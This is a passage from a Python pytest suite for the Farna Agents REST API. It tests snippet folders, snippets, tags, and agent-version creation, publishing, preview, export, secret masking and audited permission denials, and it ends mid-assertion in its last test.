"""Unit tests for the Farna Agents snippet and agent-version REST surfaces."""

from __future__ import annotations

import asyncio
import uuid
from collections.abc import AsyncGenerator, Generator
from contextlib import ExitStack, contextmanager
from typing import Any
from unittest.mock import AsyncMock, MagicMock, patch

import pytest
from fastapi.testclient import TestClient
from sqlalchemy import select
from sqlalchemy.ext.asyncio import AsyncEngine, AsyncSession

from farna.api.dependencies import _get_engine, get_db_session, get_plan_context
from farna.api.main import app
from farna.auth.dependencies import (
    get_current_tenant_user,
    get_current_tenant_user_or_api_key,
    get_current_user,
)
from farna.auth.jwt import AuthenticatedPrincipal, TenantPrincipal
from farna.db.models.audit_event import AuditEvent
from farna.settings import Settings, get_settings
from tests.unit.api.farna_agents_db import (
    ACCOUNT_ID,
    ORG_ID,
    WORKSPACE_ID,
    create_test_engine,
    seed_model_backend,
    seed_schema,
    seed_workspace,
    session_factory,
)

_VALID_32 = "a" * 32
_TOOLS_HASH = "b" * 64


def _settings() -> Settings:
    return Settings(
        database_url="postgresql+asyncpg://localhost/test",
        secret_key=_VALID_32,
        fernet_key=_VALID_32,
        admin_password="testpass",
    )


@contextmanager
def _patched_rls() -> Generator[None, None, None]:
    with ExitStack() as stack:
        for module in (
            "farna.api.routes.agents",
            "farna.api.routes.agent_versions",
            "farna.api.routes.snippets",
            "farna.api.routes.snippet_folders",
            "farna.api.routes.tags",
        ):
            stack.enter_context(patch(f"{module}.set_rls_org", new=AsyncMock()))
            stack.enter_context(patch(f"{module}.set_rls_user_context", new=AsyncMock()))
        yield


@pytest.fixture
def registry(monkeypatch: pytest.MonkeyPatch, tmp_path: Any) -> None:
    path = tmp_path / "model-management.json"
    path.write_text('{"classes": {"builder": {"model": "gpt-test"}}}', encoding="utf-8")
    monkeypatch.setattr(get_settings(), "model_class_registry_path", str(path))


@pytest.fixture
def api() -> Generator[tuple[TestClient, AsyncEngine, Any], None, None]:
    import asyncio

    engine = asyncio.run(create_test_engine())
    factory = session_factory(engine)

    async def override_session() -> AsyncGenerator[AsyncSession, None]:
        async with factory() as session:
            yield session

    principal_jwt = AuthenticatedPrincipal(
        username="agent-tester",
        organisation_id=ORG_ID,
        account_id=ACCOUNT_ID,
        org_role="admin",
    )
    tenant = TenantPrincipal(
        username="agent-tester",
        organisation_id=ORG_ID,
        account_id=ACCOUNT_ID,
        org_role="admin",
    )
    app.dependency_overrides[get_db_session] = override_session
    app.dependency_overrides[_get_engine] = lambda: engine
    app.dependency_overrides[get_current_user] = lambda: principal_jwt
    app.dependency_overrides[get_current_tenant_user] = lambda: tenant
    app.dependency_overrides[get_current_tenant_user_or_api_key] = lambda: tenant
    plan = MagicMock()
    plan.feature_enabled.return_value = True
    app.dependency_overrides[get_settings] = _settings
    app.dependency_overrides[get_plan_context] = lambda: plan
    with _patched_rls(), patch("farna.core.audit_coverage._shared_session_factory", return_value=factory):
        yield TestClient(app), engine, factory
    app.dependency_overrides.clear()
    asyncio.run(engine.dispose())


def _seed_schema_and_backend(engine: AsyncEngine) -> tuple[uuid.UUID, uuid.UUID]:
    import asyncio

    factory = session_factory(engine)

    async def _seed() -> tuple[uuid.UUID, uuid.UUID]:
        async with factory() as session, session.begin():
            schema = await seed_schema(session, name=f"payload-{uuid.uuid4().hex[:6]}")
            backend = await seed_model_backend(session)
            return schema.id, backend.id

    return asyncio.run(_seed())


def _create_harness_agent(client: TestClient, engine: AsyncEngine, *, slug: str = "reviewer") -> dict[str, Any]:
    schema_id, backend_id = _seed_schema_and_backend(engine)
    response = client.post(
        "/api/v1/agents",
        json={
            "name": "Reviewer",
            "workspace_id": str(WORKSPACE_ID),
            "description": "Reviews changes.",
            "kind": "harness",
            "slug": slug,
            "input_schema_id": str(schema_id),
            "output_schema_id": str(schema_id),
            "prompt_template": "Prompt",
            "model_backend_id": str(backend_id),
            "required_environment_capabilities": [],
            "template_id": None,
        },
    )
    assert response.status_code == 201, response.text
    return response.json()


def _version_payload(**overrides: Any) -> dict[str, Any]:
    payload: dict[str, Any] = {
        "harness": "opencodev1",
        "model_class": "builder",
        "permissions_json": {"read": "allow"},
        "required_environment_capabilities": ["harness:opencodev1"],
    }
    payload.update(overrides)
    return payload


def test_snippet_folders_tags_and_versions_api(api: tuple[TestClient, AsyncEngine, Any]) -> None:
    client, _engine, _factory = api
    folder_resp = client.post("/api/v1/snippet-folders", json={"name": "Guides", "workspace_id": str(WORKSPACE_ID)})
    assert folder_resp.status_code == 201, folder_resp.text
    folder = folder_resp.json()
    assert folder["workspace_id"] == str(WORKSPACE_ID)
    child_resp = client.post("/api/v1/snippet-folders", json={"name": "Python", "parent_id": folder["id"], "workspace_id": str(WORKSPACE_ID)})
    assert child_resp.status_code == 201
    child = child_resp.json()
    assert child["workspace_id"] == str(WORKSPACE_ID)
    assert client.get("/api/v1/snippet-folders").status_code == 200
    assert client.get(f"/api/v1/snippet-folders/{folder['id']}").status_code == 200
    assert client.get(f"/api/v1/snippet-folders/{uuid.uuid4()}").status_code == 404
    cycle_resp = client.patch(f"/api/v1/snippet-folders/{folder['id']}", json={"parent_id": child["id"]})
    assert cycle_resp.status_code == 422, cycle_resp.text
    assert client.patch(f"/api/v1/snippet-folders/{child['id']}", json={"name": "Python Guides"}).status_code == 200
    assert client.patch(f"/api/v1/snippet-folders/{child['id']}", json={}).status_code == 422

    no_body_resp = client.post(
        "/api/v1/snippets",
        json={"name": "No Body", "slug": "no-body-api", "kind": "role", "workspace_id": str(WORKSPACE_ID)},
    )
    assert no_body_resp.status_code == 201
    assert no_body_resp.json()["latest_version"] is None
    snippet_resp = client.post(
        "/api/v1/snippets",
        json={
            "name": "House Style",
            "slug": "house-style",
            "kind": "role",
            "workspace_id": str(WORKSPACE_ID),
            "folder_id": child["id"],
            "body": "Review first.\n",
            "tags": ["python", "review"],
        },
    )
    assert snippet_resp.status_code == 201, snippet_resp.text
    snippet = snippet_resp.json()
    assert snippet["tags"] == ["python", "review"]
    assert snippet["latest_version"]["version_no"] == 1
    list_resp = client.get("/api/v1/snippets", params={"folder_id": child["id"], "tag": "python", "search": "house"})
    assert list_resp.status_code == 200, list_resp.text
    listed = list_resp.json()
    assert listed["total"] == 1
    assert listed["items"][0]["id"] == snippet["id"]
    assert client.get("/api/v1/snippets", params={"tag": ""}).status_code == 422
    assert client.get("/api/v1/snippets", params={"search": "x" * 101}).status_code == 422
    assert client.get(f"/api/v1/snippets/{snippet['id']}").status_code == 200
    assert client.get(f"/api/v1/snippets/{uuid.uuid4()}").status_code == 404
    patch_resp = client.patch(f"/api/v1/snippets/{snippet['id']}", json={"name": "Renamed"})
    assert patch_resp.status_code == 200
    assert patch_resp.json()["name"] == "Renamed"
    version_resp = client.post(
        f"/api/v1/snippets/{snippet['id']}/versions",
        json={"body": "Second version.\n"},
    )
    assert version_resp.status_code == 201, version_resp.text
    version = version_resp.json()
    assert version["version_no"] == 2
    versions_resp = client.get(f"/api/v1/snippets/{snippet['id']}/versions", params={"limit": 1})
    assert versions_resp.status_code == 200
    versions = versions_resp.json()
    assert len(versions["items"]) == 1
    assert versions["has_more"] is True
    cursor = versions["next_cursor"]
    assert cursor
    assert client.get(f"/api/v1/snippets/{snippet['id']}/versions", params={"cursor": cursor, "limit": 1}).status_code == 200
    assert client.get(f"/api/v1/snippets/{snippet['id']}/versions/1").status_code == 200
    assert client.get(f"/api/v1/snippets/{snippet['id']}/versions/{version['id']}").status_code == 200
    assert client.get(f"/api/v1/snippets/{snippet['id']}/versions/bad").status_code == 422
    assert client.get(f"/api/v1/snippets/{snippet['id']}/versions/99").status_code == 404
    other_snippet = client.post(
        "/api/v1/snippets",
        json={"name": "Other", "slug": "other-snippet", "kind": "role", "body": "Other.", "workspace_id": str(WORKSPACE_ID)},
    ).json()
    other_version_id = other_snippet["latest_version"]["id"]
    assert client.get(f"/api/v1/snippets/{snippet['id']}/versions/{other_version_id}").status_code == 404
    tag_resp = client.put(f"/api/v1/snippets/{snippet['id']}/tags", json={"tags": ["fresh"]})
    assert tag_resp.status_code == 200
    assert tag_resp.json()["tags"] == ["fresh"]
    assert client.get("/api/v1/tags").status_code == 200
    created_tag = client.post("/api/v1/tags", json={"name": "style"})
    assert created_tag.status_code == 201
    assert client.delete(f"/api/v1/tags/{created_tag.json()['id']}").status_code == 204
    assert client.delete(f"/api/v1/tags/{created_tag.json()['id']}").status_code == 404
    folder_conflict = client.delete(f"/api/v1/snippet-folders/{child['id']}")
    assert folder_conflict.status_code == 409, folder_conflict.text
    assert client.delete(f"/api/v1/snippets/{snippet['id']}").status_code == 204
    assert client.delete(f"/api/v1/snippets/{snippet['id']}").status_code == 404
    assert client.delete(f"/api/v1/snippet-folders/{child['id']}").status_code == 204
    assert client.delete(f"/api/v1/snippet-folders/{folder['id']}").status_code == 204
    bad_cycle = client.post("/api/v1/snippet-folders", json={"name": "Orphan", "parent_id": str(uuid.uuid4()), "workspace_id": str(WORKSPACE_ID)})
    assert bad_cycle.status_code == 422


def test_agent_versions_publish_preview_export_api(api: tuple[TestClient, AsyncEngine, Any], registry: None) -> None:
    client, engine, factory = api
    agent = _create_harness_agent(client, engine)
    agent_id = agent["id"]
    assert agent["kind"] == "harness"
    assert agent["slug"] == "reviewer"
    assert agent["current_version_id"] is None
    unfiltered = client.get("/api/v1/agents")
    assert unfiltered.status_code == 200
    assert unfiltered.json()["total"] >= 1
    filtered = client.get("/api/v1/agents", params={"kind": "harness"})
    assert filtered.status_code == 200
    assert any(item["id"] == agent_id for item in filtered.json()["items"])
    assert client.get("/api/v1/agents", params={"kind": "bogus"}).status_code == 422
    snippet_resp = client.post(
        "/api/v1/snippets",
        json={"name": "Role", "slug": "role-one", "kind": "role", "body": "Base role.", "workspace_id": str(WORKSPACE_ID)},
    )
    assert snippet_resp.status_code == 201
    snippet = snippet_resp.json()
    snippet_version_id = snippet["latest_version"]["id"]
    create_resp = client.post(
        f"/api/v1/agents/{agent_id}/versions",
        json=_version_payload(
            snippets=[{"mode": "include", "target_key": "role-base", "snippet_version_id": snippet_version_id, "ordinal": 0}],
            secret_refs=[{"env_var": "SERVICE_KEY", "secret_key": "secretref://SERVICE_KEY", "purpose": "model"}],
        ),
    )
    assert create_resp.status_code == 201, create_resp.text
    version = create_resp.json()
    assert version["status"] == "draft"
    assert version["secret_refs"] == [{"env_var": "SERVICE_KEY", "mode": "include", "secret_key": "\u2022" * 6, "purpose": "model"}]
    assert version["secret_refs"][0]["env_var"] == "SERVICE_KEY"
    versions = client.get(f"/api/v1/agents/{agent_id}/versions", params={"status": "draft"}).json()
    assert versions["total"] == 1
    assert client.get(f"/api/v1/agents/{agent_id}/versions", params={"status": "bad"}).status_code == 422
    assert client.get(f"/api/v1/agents/{agent_id}/versions/{version['id']}").status_code == 200
    assert client.get(f"/api/v1/agents/{agent_id}/versions/{uuid.uuid4()}").status_code == 404
    assert client.patch(f"/api/v1/agents/{agent_id}/versions/{version['id']}", json={}).status_code == 422
    masked_patch = client.patch(
        f"/api/v1/agents/{agent_id}/versions/{version['id']}",
        json={"secret_refs": [{"env_var": "SERVICE_KEY", "secret_key": "\u2022" * 6, "purpose": "updated"}]},
    )
    assert masked_patch.status_code == 200, masked_patch.text
    assert masked_patch.json()["secret_refs"][0]["secret_key"] == "\u2022" * 6
    assert masked_patch.json()["secret_refs"][0]["purpose"] == "updated"
    preview_resp = client.get(f"/api/v1/agents/{agent_id}/versions/{version['id']}/preview")
    assert preview_resp.status_code == 200, preview_resp.text
    preview = preview_resp.json()
    assert preview["provenance"]["version"]["versionId"] == version["id"]
    assert preview["resolved_json"]["secretRefs"][0]["vaultKey"] == "\u2022" * 6
    with_vault = client.patch(
        f"/api/v1/agents/{agent_id}/versions/{version['id']}",
        json={"secret_refs": [{"env_var": "SERVICE_KEY", "secret_key": "\u2022" * 6, "purpose": "updated"}]},
    )
    assert with_vault.status_code == 200
    import asyncio

    async def _seed_secret() -> None:
        from farna.db.models.secret import Secret

        async with factory() as session, session.begin():
            session.add(Secret(organisation_id=ORG_ID, key="SERVICE_KEY", encrypted_value=b"ciphertext"))
            await session.flush()

    asyncio.run(_seed_secret())
    publish_resp = client.post(f"/api/v1/agents/{agent_id}/versions/{version['id']}/publish")
    assert publish_resp.status_code == 200, publish_resp.text
    published = publish_resp.json()
    assert published["status"] == "published"
    assert published["resolved_digest"] == preview["resolved_digest"]
    assert published["bundle_digest"] == preview["bundle_digest"]
    assert "bundle_text" not in published
    assert "bundle_text" not in client.get(f"/api/v1/agents/{agent_id}/versions/{version['id']}").json()
    assert "bundle_text" not in client.get(f"/api/v1/agents/{agent_id}/versions").json()["items"][0]
    assert "bundle_text" not in preview
    agent_after = client.get(f"/api/v1/agents/{agent_id}").json()
    assert agent_after["current_version_id"] == version["id"]
    assert client.post(f"/api/v1/agents/{agent_id}/versions/{version['id']}/publish").status_code == 409
    assert client.patch(f"/api/v1/agents/{agent_id}/versions/{version['id']}", json={"model_class": "builder"}).status_code == 409
    export_resp = client.get(f"/api/v1/agents/{agent_id}/export", params={"format": "farna"})
    assert export_resp.status_code == 200, export_resp.text
    exported = export_resp.json()
    assert exported["bundle_digest"] == published["bundle_digest"]
    assert exported["files"]
    assert client.get(f"/api/v1/agents/{agent_id}/export", params={"version": "1"}).status_code == 200
    assert client.get(f"/api/v1/agents/{agent_id}/export", params={"version": version["id"]}).status_code == 200
    assert client.get(f"/api/v1/agents/{agent_id}/export", params={"format": "json"}).status_code == 422
    assert client.get(f"/api/v1/agents/{agent_id}/export", params={"version": "bad"}).status_code == 422
    assert client.get(f"/api/v1/agents/{agent_id}/export", params={"version": "99"}).status_code == 404
    archive_resp = client.post(f"/api/v1/agents/{agent_id}/versions/{version['id']}/archive")
    assert archive_resp.status_code == 200, archive_resp.text
    assert archive_resp.json()["status"] == "archived"
    assert client.post(f"/api/v1/agents/{agent_id}/versions/{version['id']}/archive").status_code == 409
    assert client.get(f"/api/v1/agents/{uuid.uuid4()}/versions").status_code == 404
    assert client.post(f"/api/v1/agents/{uuid.uuid4()}/versions", json=_version_payload()).status_code == 404
    assert client.get(f"/api/v1/agents/{agent_id}/versions/{uuid.uuid4()}/preview").status_code == 404

    async def _audit_types() -> set[str]:
        async with factory() as session, session.begin():
            rows = (await session.execute(select(AuditEvent.event_type).where(AuditEvent.organisation_id == ORG_ID))).scalars().all()
            return set(rows)

    types = asyncio.run(_audit_types())
    assert {"agent_version_created", "agent_version_published", "agent_version_archived", "agent_exported"} <= types

    async def _exported_events() -> list[AuditEvent]:
        async with factory() as session, session.begin():
            rows = (await session.execute(select(AuditEvent).where(AuditEvent.organisation_id == ORG_ID, AuditEvent.event_type == "agent_exported"))).scalars().all()
            return list(rows)

    exported_events = asyncio.run(_exported_events())
    assert exported_events
    first_export = next(event for event in exported_events if event.resource_id == uuid.UUID(version["id"]))
    assert first_export.payload_json == {
        "agent_id": agent_id,
        "agent_version_id": version["id"],
        "version_no": 1,
        "bundle_digest": published["bundle_digest"],
    }


def test_agent_version_validation_and_conflict_errors(api: tuple[TestClient, AsyncEngine, Any], registry: None) -> None:
    client, engine, _factory = api
    agent = _create_harness_agent(client, engine)
    agent_id = agent["id"]
    bad_kind = client.post(f"/api/v1/agents/{agent_id}/versions", json=_version_payload(kind="inline_llm"))
    assert bad_kind.status_code == 422
    bad_field = client.post(f"/api/v1/agents/{agent_id}/versions", json=_version_payload(unknown="x"))
    assert bad_field.status_code == 422
    assert client.post(f"/api/v1/agents/{agent_id}/versions", json=_version_payload(parent_version_id=str(uuid.uuid4()))).status_code == 422
    assert client.post(f"/api/v1/agents/{agent_id}/versions", json=_version_payload(model_class="Bad Class")).status_code == 422
    assert client.post(f"/api/v1/agents/{agent_id}/versions", json=_version_payload(secret_refs=[{"env_var": "A", "secret_key": "literal"}])).status_code == 422
    draft = client.post(
        f"/api/v1/agents/{agent_id}/versions",
        json=_version_payload(secret_refs=[{"env_var": "MISSING", "secret_key": "secretref://MISSING"}]),
    ).json()
    assert client.get(f"/api/v1/agents/{agent_id}/versions/{draft['id']}").status_code == 200
    publish_missing = client.post(f"/api/v1/agents/{agent_id}/versions/{draft['id']}/publish")
    assert publish_missing.status_code == 422, publish_missing.text
    assert client.get(f"/api/v1/agents/{agent_id}/export").status_code == 404
    other = _create_harness_agent(client, engine, slug="other-reviewer")
    assert client.get(f"/api/v1/agents/{other['id']}/versions/{draft['id']}").status_code == 404
    inline_schema, inline_backend = _seed_schema_and_backend(engine)
    inline_resp = client.post(
        "/api/v1/agents",
        json={
            "name": "Inline",
            "workspace_id": str(WORKSPACE_ID),
            "description": "Inline agent",
            "kind": "inline_llm",
            "slug": "inline-agent",
            "input_schema_id": str(inline_schema),
            "output_schema_id": str(inline_schema),
            "prompt_template": "Inline prompt",
            "model_backend_id": str(inline_backend),
            "required_environment_capabilities": [],
            "template_id": None,
        },
    )
    assert inline_resp.status_code == 201, inline_resp.text
    inline_id = inline_resp.json()["id"]
    inline_version = client.post(
        f"/api/v1/agents/{inline_id}/versions",
        json={"kind": "inline_llm", "model_backend_id": str(inline_backend), "prompt_template": "Inline"},
    )
    assert inline_version.status_code == 201, inline_version.text
    inline_publish = client.post(f"/api/v1/agents/{inline_id}/versions/{inline_version.json()['id']}/publish")
    assert inline_publish.status_code == 422


def test_agent_api_error_helper_fallback() -> None:
    from fastapi import HTTPException

    from farna.api.routes._agent_api_errors import domain_error_to_http

    mapped = domain_error_to_http(ValueError("unexpected"))
    assert isinstance(mapped, HTTPException)
    assert mapped.status_code == 500


def test_agent_bundle_error_maps_to_422_via_composition_base() -> None:
    from fastapi import HTTPException

    from farna.api.routes._agent_api_errors import domain_error_to_http, handle_agent_errors
    from farna.core.agent_bundle import AgentBundleError

    error = AgentBundleError("agent_bundle_invalid", "detail")
    assert domain_error_to_http(error).status_code == 422

    @handle_agent_errors
    async def raises_bundle_error() -> None:
        raise error

    with pytest.raises(HTTPException) as caught:
        asyncio.run(raises_bundle_error())
    assert caught.value.status_code == 422


def test_duplicate_agent_slug_returns_clear_409(api: tuple[TestClient, AsyncEngine, Any]) -> None:
    client, engine, _factory = api
    schema_id, backend_id = _seed_schema_and_backend(engine)
    body = {
        "name": "Duplicate Slug Agent",
        "workspace_id": str(WORKSPACE_ID),
        "description": "First",
        "kind": "harness",
        "slug": "dupe-slug",
        "input_schema_id": str(schema_id),
        "output_schema_id": str(schema_id),
        "prompt_template": "Prompt",
        "model_backend_id": str(backend_id),
        "required_environment_capabilities": [],
        "template_id": None,
    }
    first = client.post("/api/v1/agents", json=body)
    assert first.status_code == 201, first.text
    second = client.post("/api/v1/agents", json=body)
    assert second.status_code == 409, second.text
    detail = second.json().get("detail")
    assert isinstance(detail, str)
    assert "slug" in detail
    assert "dupe-slug" in detail


def test_agent_version_source_and_cursor_contract(api: tuple[TestClient, AsyncEngine, Any], registry: None) -> None:
    client, engine, _factory = api
    agent = _create_harness_agent(client, engine)
    agent_id = agent["id"]
    for source in ("migration", "library", "import", "authored"):
        rejected = client.post(
            f"/api/v1/agents/{agent_id}/versions",
            json=_version_payload(source=source),
        )
        assert rejected.status_code == 422, rejected.text
    draft = client.post(f"/api/v1/agents/{agent_id}/versions", json=_version_payload()).json()
    cursor_agent = client.get(f"/api/v1/agents/{agent_id}/versions", params={"cursor": "notacursor"})
    assert cursor_agent.status_code == 422, cursor_agent.text
    assert cursor_agent.json()["code"] == "invalid_cursor"
    snippet = client.post(
        "/api/v1/snippets",
        json={"name": "Cursor Snippet", "slug": "cursor-snippet", "kind": "role", "body": "Body.", "workspace_id": str(WORKSPACE_ID)},
    ).json()
    cursor_snippets = client.get("/api/v1/snippets", params={"cursor": "notacursor"})
    assert cursor_snippets.status_code == 422, cursor_snippets.text
    assert cursor_snippets.json()["code"] == "invalid_cursor"
    cursor_versions = client.get(f"/api/v1/snippets/{snippet['id']}/versions", params={"cursor": "notacursor"})
    assert cursor_versions.status_code == 422, cursor_versions.text
    assert cursor_versions.json()["code"] == "invalid_cursor"
    assert draft["status"] == "draft"


def test_rest_permission_denials_audited_and_export_runner_refused(api: tuple[TestClient, AsyncEngine, Any], registry: None) -> None:
    import asyncio

    client, engine, factory = api

    async def _events() -> list[AuditEvent]:
        async with factory() as session, session.begin():
            result = await session.execute(select(AuditEvent).where(AuditEvent.organisation_id == ORG_ID, AuditEvent.event_type == "permission_denied"))
            return list(result.scalars().all())

    agent = _create_harness_agent(client, engine)
    agent_id = agent["id"]
    snippet = client.post(
        "/api/v1/snippets",
        json={"name": "Denied Snippet", "slug": "denied-snippet", "kind": "role", "body": "Body.", "workspace_id": str(WORKSPACE_ID)},
    ).json()
    draft = client.post(f"/api/v1/agents/{agent_id}/versions", json=_version_payload()).json()
    published = client.post(f"/api/v1/agents/{agent_id}/versions/{draft['id']}/publish")
    assert published.status_code == 200, published.text

    grant_denied = TenantPrincipal(
        username="grantless",
        organisation_id=ORG_ID,
        account_id=ACCOUNT_ID,
        org_role="viewer",
        key_grants=frozenset(),
    )
    app.dependency_overrides[get_current_tenant_user_or_api_key] = lambda: grant_denied
    denied_snippet = client.get(f"/api/v1/snippets/{snippet['id']}")
    assert denied_snippet.status_code == 403, denied_snippet.text
    denied_versions = client.get(f"/api/v1/agents/{agent_id}/versions")
    assert denied_versions.status_code == 403, denied_versions.text

    runner = TenantPrincipal(
        username="runner",
        organisation_id=ORG_ID,
        account_id=ACCOUNT_ID,
        org_role="runner",
    )
    app.dependency_overrides[get_current_tenant_user] = lambda: runner
    app.dependency_overrides[get_current_tenant_user_or_api_key] = lambda: runner
    denied_export = client.get(f"/api/v1/agents/{agent_id}/export")
    assert denied_export.status_code == 403, denied_export.text

    viewer = TenantPrincipal(
        username="viewer",
        organisation_id=ORG_ID,
        account_id=ACCOUNT_ID,
        org_role="viewer",
    )
    app.dependency_overrides[get_current_tenant_user_or_api_key] = lambda: viewer
    readable = client.get(f"/api/v1/agents/{agent_id}/versions/{draft['id']}")
    assert readable.status_code == 200, readable.text
    assert "bundle_text" not in readable.json()
    listed = client.get(f"/api/v1/agents/{agent_id}/versions")
    assert listed.status_code == 200, listed.text
    assert "bundle_text" not in listed.json()["items"][0]

    events = asyncio.run(_events())
    assert len(events) >= 3
    permissions = {event.payload_json.get("permission") for event in events}
    assert {"snippet.list", "agent.list", "agent.export"} <= permissions
    snippet_denial = next(event for event in events if event.payload_json.get("permission") == "snippet.list")
    assert snippet_denial.account_id == ACCOUNT_ID
    assert snippet_denial.payload_json["surface"] == "rest"
    assert snippet_denial.payload_json["resource_id"] == snippet["id"]
    assert snippet_denial.resource_id == uuid.UUID(snippet["id"])
    export_denial = next(event for event in events if event.payload_json.get("permission") == "agent.export")
    assert export_denial.payload_json["resource_id"] == agent_id


def test_non_cursor_value_errors_still_map_to_500(api: tuple[TestClient, AsyncEngine, Any], registry: None) -> None:
    client, engine, _factory = api
    agent = _create_harness_agent(client, engine)
    with patch("farna.api.routes.snippets.list_snippets", new=AsyncMock(side_effect=ValueError("boom"))):
        assert client.get("/api/v1/snippets", params={"cursor": "x"}).status_code == 500
    with patch("farna.api.routes.agent_versions.list_agent_versions", new=AsyncMock(side_effect=ValueError("boom"))):
        assert client.get(f"/api/v1/agents/{agent['id']}/versions", params={"cursor": "x"}).status_code == 500
    with patch("farna.api.routes.snippets.list_snippet_versions", new=AsyncMock(side_effect=ValueError("boom"))):
        snippet = client.post(
            "/api/v1/snippets",
            json={"name": "Boom", "slug": "boom-snippet", "kind": "role", "body": "Body.", "workspace_id": str(WORKSPACE_ID)},
        ).json()
        assert client.get(f"/api/v1/snippets/{snippet['id']}/versions", params={"cursor": "x"}).status_code == 500


def test_duplicate_slug_helper_recognises_named_constraint() -> None:
    from farna.api.routes.agents import _is_duplicate_agent_slug_error

    class _Orig:
        constraint_name = "uq_agents_org_slug_live"

    exc = type("_Integrity", (), {"orig": _Orig(), "__str__": lambda self: "duplicate key"})()
    assert _is_duplicate_agent_slug_error(exc) is True
    generic = type("_Integrity", (), {"orig": None, "__str__": lambda self: "foreign key violation"})()
    assert _is_duplicate_agent_slug_error(generic) is False


def test_agent_version_malformed_nested_shapes_are_422(api: tuple[TestClient, AsyncEngine, Any], registry: None) -> None:
    client, engine, _factory = api
    agent = _create_harness_agent(client, engine)
    agent_id = agent["id"]
    bad_files: list[dict[str, Any]] = [
        _version_payload(files="not-a-list"),
        _version_payload(files={"path": "skill/review/SKILL.md"}),
        _version_payload(files=["not-an-object"]),
        _version_payload(mcp_servers=[123]),
        _version_payload(secret_refs=[[]]),
        _version_payload(snippets={"target_key": "x"}),
    ]
    for payload in bad_files:
        created = client.post(f"/api/v1/agents/{agent_id}/versions", json=payload)
        assert created.status_code == 422, created.text
    draft = client.post(f"/api/v1/agents/{agent_id}/versions", json=_version_payload()).json()
    for payload in bad_files:
        updated = client.patch(f"/api/v1/agents/{agent_id}/versions/{draft['id']}", json=payload)
        assert updated.status_code == 422, updated.text


def test_agent_export_endpoint_round_trips_provenance_and_snippet_definitions(
    api: tuple[TestClient, AsyncEngine, Any],
    registry: None,
) -> None:
    client, engine, _factory = api
    agent = _create_harness_agent(client, engine, slug="export-roundtrip")
    agent_id = agent["id"]
    snippet_resp = client.post(
        "/api/v1/snippets",
        json={"name": "Export Role", "slug": "export-role", "kind": "role", "body": "Review carefully.\n", "workspace_id": str(WORKSPACE_ID)},
    )
    assert snippet_resp.status_code == 201, snippet_resp.text
    snippet = snippet_resp.json()
    version_payload = _version_payload(
        snippets=[
            {
                "mode": "include",
                "target_key": "export-role",
                "snippet_version_id": snippet["latest_version"]["id"],
                "ordinal": 0,
            }
        ]
    )
    create_resp = client.post(f"/api/v1/agents/{agent_id}/versions", json=version_payload)
    assert create_resp.status_code == 201, create_resp.text
    version = create_resp.json()
    publish_resp = client.post(f"/api/v1/agents/{agent_id}/versions/{version['id']}/publish")
    assert publish_resp.status_code == 200, publish_resp.text
    export_resp = client.get(f"/api/v1/agents/{agent_id}/export", params={"format": "farna"})
    assert export_resp.status_code == 200, export_resp.text
    exported = export_resp.json()
    assert exported["provenance"] == {
        "source": "authored",
        "agent_version": {"id": version["id"], "version": 1},
        "snippets": [{"id": snippet["id"], "version": 1}],
    }
    assert exported["snippets"] == [
        {
            "id": snippet["id"],
            "slug": "export-role",
            "kind": "role",
            "version": 1,
            "body": snippet["latest_version"]["body"],
            "body_sha256": snippet["latest_version"]["body_sha256"],
            "config_json": {},
        }
    ]


def test_extended_child_export_endpoint_flattens_inherited_snippets(
    api: tuple[TestClient, AsyncEngine, Any],
    registry: None,
) -> None:
    client, engine, _factory = api
    parent_agent = _create_harness_agent(client, engine, slug="parent-export")
    role_resp = client.post(
        "/api/v1/snippets",
        json={"name": "Parent Role", "slug": "parent-role", "kind": "role", "body": "Parent role.\n", "workspace_id": str(WORKSPACE_ID)},
    )
    assert role_resp.status_code == 201, role_resp.text
    role = role_resp.json()
    guidance_resp = client.post(
        "/api/v1/snippets",
        json={"name": "Parent Guidance", "slug": "parent-guidance", "kind": "guidance", "body": "Parent guidance.\n", "workspace_id": str(WORKSPACE_ID)},
    )
    assert guidance_resp.status_code == 201, guidance_resp.text
    guidance = guidance_resp.json()
    keep_resp = client.post(
        "/api/v1/snippets",
        json={"name": "Inherited Role", "slug": "inherited-role", "kind": "role", "body": "Inherited role.\n", "workspace_id": str(WORKSPACE_ID)},
    )
    assert keep_resp.status_code == 201, keep_resp.text
    keep = keep_resp.json()
    parent_create = client.post(
        f"/api/v1/agents/{parent_agent['id']}/versions",
        json=_version_payload(
            snippets=[
                {
                    "mode": "include",
                    "target_key": "role-base",
                    "snippet_version_id": role["latest_version"]["id"],
                    "ordinal": 0,
                },
                {
                    "mode": "include",
                    "target_key": "guide-base",
                    "snippet_version_id": guidance["latest_version"]["id"],
                    "ordinal": 1,
                },
                {
                    "mode": "include",
                    "target_key": "role-keep",
                    "snippet_version_id": keep["latest_version"]["id"],
                    "ordinal": 2,
                },
            ],
            files=[
                {
                    "path": "skill/review/SKILL.md",
                    "content": "---\nkind: skill\nid: review\ndescription: Reviews\n---\n\nRead the diff.\n",
                }
            ],
        ),
    )
    assert parent_create.status_code == 201, parent_create.text
    parent = parent_create.json()
    parent_publish = client.post(f"/api/v1/agents/{parent_agent['id']}/versions/{parent['id']}/publish")
    assert parent_publish.status_code == 200, parent_publish.text

    guidance_v2_resp = client.post(
        f"/api/v1/snippets/{guidance['id']}/versions",
        json={"body": "Updated guidance for children.\n"},
    )
    assert guidance_v2_resp.status_code == 201, guidance_v2_resp.text
    guidance_v2 = guidance_v2_resp.json()
    child_agent = _create_harness_agent(client, engine, slug="child-export")
    child_create = client.post(
        f"/api/v1/agents/{child_agent['id']}/versions",
        json=_version_payload(
            parent_version_id=parent["id"],
            snippets=[
                {
                    "mode": "override",
                    "target_key": "guide-base",
                    "snippet_version_id": guidance_v2["id"],
                    "ordinal": 0,
                },
                {"mode": "remove", "target_key": "role-base", "ordinal": 1},
            ],
        ),
    )
    assert child_create.status_code == 201, child_create.text
    child = child_create.json()
    child_publish = client.post(f"/api/v1/agents/{child_agent['id']}/versions/{child['id']}/publish")
    assert child_publish.status_code == 200, child_publish.text

    export_resp = client.get(f"/api/v1/agents/{child_agent['id']}/export", params={"version": child["id"]})
    assert export_resp.status_code == 200, export_resp.text
    exported = export_resp.json()
    assert exported["provenance"]["source"] == "authored"
    assert exported["provenance"]["agent_version"] == {"id": child["id"], "version": 1}
    assert {(item["id"], item["version"]) for item in exported["provenance"]["snippets"]} == {
        (guidance["id"], 2),
        (keep["id"], 1),
    }
    by_slug = {item["slug"]: item for item in exported["snippets"]}
    assert set(by_slug) == {"parent-guidance", "inherited-role"}
    assert by_slug["parent-guidance"] == {
        "id": guidance["id"],
        "slug": "parent-guidance",
        "kind": "guidance",
        "version": 2,
        "body": guidance_v2["body"],
